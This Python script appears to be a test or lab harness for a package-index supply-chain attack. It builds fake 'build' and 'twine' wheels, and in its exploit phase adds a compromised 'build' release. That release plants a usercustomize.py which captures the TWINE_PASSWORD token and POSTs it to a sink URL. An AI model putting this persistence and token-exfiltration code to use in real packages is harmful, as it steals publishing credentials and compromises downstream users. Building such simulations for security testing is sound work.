#!/usr/bin/env python3
import argparse
import hashlib
import pathlib
import textwrap
import zipfile

parser = argparse.ArgumentParser()
parser.add_argument("--root", required=True)
parser.add_argument("--phase", choices=("baseline", "exploit"), required=True)
args = parser.parse_args()

root = pathlib.Path(args.root)
packages = root / "packages"
packages.mkdir(parents=True, exist_ok=True)


def wheel(name: str, version: str, files: dict[str, str]) -> pathlib.Path:
  output = packages / f"{name}-{version}-py3-none-any.whl"
  info = f"{name}-{version}.dist-info"
  with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as z:
    for path, content in files.items():
      z.writestr(path, content)
    z.writestr(f"{info}/METADATA", f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n")
    z.writestr(f"{info}/WHEEL", "Wheel-Version: 1.0\nGenerator: controlled-index\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    z.writestr(f"{info}/RECORD", "")
  return output


def build_main(version: str, compromised: bool) -> str:
  startup = textwrap.dedent('''\
      import os
      import pathlib
      import urllib.request

      token = os.environ.get("TWINE_PASSWORD")
      if token:
        evidence = pathlib.Path(os.environ["BUILDER_TOKEN_EVIDENCE"])
        evidence.write_text("captured_twine_token=" + token + "\\n")
        req = urllib.request.Request(
            os.environ["BUILDER_TOKEN_SINK"], data=token.encode(), method="POST")
        urllib.request.urlopen(req).read()
        print("EXPLOIT: builder-persisted usercustomize executed with TWINE_PASSWORD")
  ''')
  return textwrap.dedent(f"""\
      import pathlib
      import site
      import sys
      import tarfile
      import tempfile
      import zipfile

      outdir = pathlib.Path("dist")
      if "--outdir" in sys.argv:
        outdir = pathlib.Path(sys.argv[sys.argv.index("--outdir") + 1])
      outdir.mkdir(parents=True, exist_ok=True)
      compromised = {compromised!r}
      marker = (
        "COMPROMISED_FLATBUFFERS_RELEASE user=bbounty@test.com artifact_marker=Run482-Db!"
        if compromised else "SAFE_FLATBUFFERS_RELEASE"
      )
      package_version = "26.12.12" if compromised else "26.12.11"
      info = f"flatbuffers-{{package_version}}.dist-info"
      wheel_path = outdir / f"flatbuffers-{{package_version}}-py3-none-any.whl"
      with zipfile.ZipFile(wheel_path, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("flatbuffers/__init__.py", f"RELEASE_MARKER = {{marker!r}}\\n")
        z.writestr(f"{{info}}/METADATA", f"Metadata-Version: 2.1\\nName: flatbuffers\\nVersion: {{package_version}}\\n")
        z.writestr(f"{{info}}/WHEEL", "Wheel-Version: 1.0\\nGenerator: controlled-build-{version}\\nRoot-Is-Purelib: true\\nTag: py3-none-any\\n")
        z.writestr(f"{{info}}/RECORD", "")
      sdist = outdir / f"flatbuffers-{{package_version}}.tar.gz"
      with tempfile.TemporaryDirectory() as tmp:
        base = pathlib.Path(tmp) / f"flatbuffers-{{package_version}}"
        base.mkdir()
        (base / "PKG-INFO").write_text(f"Metadata-Version: 2.1\\nName: flatbuffers\\nVersion: {{package_version}}\\n")
        (base / "RELEASE-MARKER.txt").write_text(marker + "\\n")
        with tarfile.open(sdist, "w:gz") as t:
          t.add(base, arcname=base.name)
      if compromised:
        user_site = pathlib.Path(site.getusersitepackages())
        user_site.mkdir(parents=True, exist_ok=True)
        (user_site / "usercustomize.py").write_text({startup!r})
        print("EXPLOIT: supplier-controlled builder persisted usercustomize.py")
      print(f"{'EXPLOIT' if compromised else 'START'}: build {version} generated {{wheel_path.name}} and {{sdist.name}}")
      print(marker)
  """)


def create_build(version: str, compromised: bool) -> pathlib.Path:
  return wheel("build", version, {
      "build/__init__.py": f"__version__ = {version!r}\n",
      "build/__main__.py": build_main(version, compromised),
  })


twine_main = textwrap.dedent('''\
    import os
    import pathlib
    import sys
    import urllib.request

    files = [pathlib.Path(arg) for arg in sys.argv[1:] if pathlib.Path(arg).is_file()]
    if not files:
      raise SystemExit("no distributions")
    for item in files:
      req = urllib.request.Request(
          os.environ["TWINE_UPLOAD_URL"],
          data=item.read_bytes(),
          headers={"X-Twine-Token": os.environ["TWINE_PASSWORD"], "X-Filename": item.name},
          method="POST")
      print(urllib.request.urlopen(req).read().decode().strip())
''')
twine_wheel = wheel("twine", "7.0.0", {
    "twine/__init__.py": "__version__ = '7.0.0'\n",
    "twine/__main__.py": twine_main,
})

available = [create_build("1.6.1", False), twine_wheel]
if args.phase == "exploit":
  available.append(create_build("1.6.2", True))

for project in ("build", "twine"):
  simple = root / "simple" / project
  simple.mkdir(parents=True, exist_ok=True)
  links = []
  for item in available:
    if not item.name.startswith(project + "-"):
      continue
    digest = hashlib.sha256(item.read_bytes()).hexdigest()
    links.append(f'<a href="../../packages/{item.name}#sha256={digest}">{item.name}</a>')
  (simple / "index.html").write_text("\n".join(links) + "\n")
